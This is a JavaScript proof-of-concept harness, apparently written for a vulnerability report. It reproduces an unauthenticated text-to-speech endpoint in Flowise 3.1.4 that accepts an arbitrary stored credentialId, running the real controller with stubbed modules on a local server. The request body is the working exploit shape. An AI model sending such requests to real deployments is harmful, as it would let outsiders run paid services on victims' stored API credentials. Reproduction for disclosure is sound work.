import { createRequire } from "node:module";
import { existsSync, readFileSync } from "node:fs";
import { createServer } from "node:http";
import { join } from "node:path";

const reproDir = process.env.FLOWISE_DIR;
const flowiseDir = reproDir && join(reproDir, "node_modules/flowise");
const componentsDir = reproDir && join(reproDir, "node_modules/flowise-components");
const controllerPath = flowiseDir && join(flowiseDir, "dist/controllers/text-to-speech/index.js");
if (!controllerPath || !existsSync(controllerPath)) {
  console.error(
    "Set FLOWISE_DIR to an install containing flowise@3.1.4 and flowise-components@3.1.4",
  );
  process.exit(1);
}

const require = createRequire(import.meta.url);
const Module = require("node:module");
const flowisePackage = JSON.parse(readFileSync(join(flowiseDir, "package.json"), "utf8"));
const componentsPackage = JSON.parse(readFileSync(join(componentsDir, "package.json"), "utf8"));
const constants = readFileSync(join(flowiseDir, "dist/utils/constants.js"), "utf8");
const chatflowsController = readFileSync(
  join(flowiseDir, "dist/controllers/chatflows/index.js"),
  "utf8",
);
const textToSpeech = readFileSync(join(componentsDir, "dist/src/textToSpeech.js"), "utf8");
const utils = readFileSync(join(componentsDir, "dist/src/utils.js"), "utf8");

let captured = null;
const fakeComponents = {
  convertTextToSpeechStream: async (text, config, options, _abort, onStart, onChunk, onEnd) => {
    captured = {
      text,
      config,
      options: { orgId: options.orgId, chatflowid: options.chatflowid, chatId: options.chatId },
    };
    onStart("mp3");
    onChunk(Buffer.from("AUDIO_FOR_ATTACKER_TEXT"));
    await onEnd();
  },
};
const appServer = {
  abortControllerPool: { add() {}, remove() {}, abort() {} },
  AppDataSource: { kind: "fake-datasource-for-harness" },
};
const fakeModules = {
  "flowise-components": fakeComponents,
  "http-status-codes": {
    StatusCodes: {
      BAD_REQUEST: 400,
      UNAUTHORIZED: 401,
      NOT_FOUND: 404,
      INTERNAL_SERVER_ERROR: 500,
    },
  },
  "../../errors/internalFlowiseError": {
    InternalFlowiseError: class extends Error {
      constructor(code, message) {
        super(message);
        this.statusCode = code;
      }
    },
  },
  "../../services/chatflows": { __esModule: true, default: { getChatflowById: async () => null } },
  "../../services/text-to-speech": { __esModule: true, default: {} },
  "../../utils": { databaseEntities: {} },
  "../../utils/getRunningExpressApp": { getRunningExpressApp: () => appServer },
};
const originalLoad = Module._load;
Module._load = function (request, parent, isMain) {
  if (Object.prototype.hasOwnProperty.call(fakeModules, request)) return fakeModules[request];
  return originalLoad.apply(this, arguments);
};

const controller = require(controllerPath).default;
const server = createServer(async (req, res) => {
  if (req.method !== "POST" || req.url !== "/api/v1/text-to-speech/generate") {
    res.statusCode = 404;
    res.end("Not Found");
    return;
  }
  let body = "";
  for await (const chunk of req) body += chunk;
  req.body = JSON.parse(body);
  await controller.generateTextToSpeech(req, res);
});

await new Promise((resolve) => server.listen(0, "127.0.0.1", resolve));
const port = server.address().port;
try {
  const response = await fetch(`http://127.0.0.1:${port}/api/v1/text-to-speech/generate`, {
    method: "POST",
    headers: { "content-type": "application/json" },
    body: JSON.stringify({
      text: "unauthenticated attacker supplied text",
      provider: "openai",
      credentialId: "11111111-1111-4111-8111-111111111111",
      chatId: "attacker-chat",
      chatMessageId: "msg-1",
    }),
  });
  console.log(`flowiseVersion=${flowisePackage.version}`);
  console.log(`flowiseComponentsVersion=${componentsPackage.version}`);
  console.log(`ttsGenerateWhitelisted=${constants.includes("/api/v1/text-to-speech/generate")}`);
  console.log(`publicChatflowSpread=${chatflowsController.includes("...chatflow, flowData:")}`);
  console.log(`getCredentialDataGlobalId=${utils.includes("id: selectedCredentialId")}`);
  console.log(`providerUsesCredential=${textToSpeech.includes("getCredentialData)(credentialId")}`);
  console.log("authHeaderSent=none");
  console.log(`httpStatus=${response.status}`);
  console.log(`contentType=${response.headers.get("content-type")}`);
  console.log(`responseBody=${JSON.stringify(await response.text())}`);
  console.log(`capturedCall=${JSON.stringify(captured)}`);
  console.log(`exactControllerPath=${controllerPath}`);
} finally {
  await new Promise((resolve) => server.close(resolve));
}
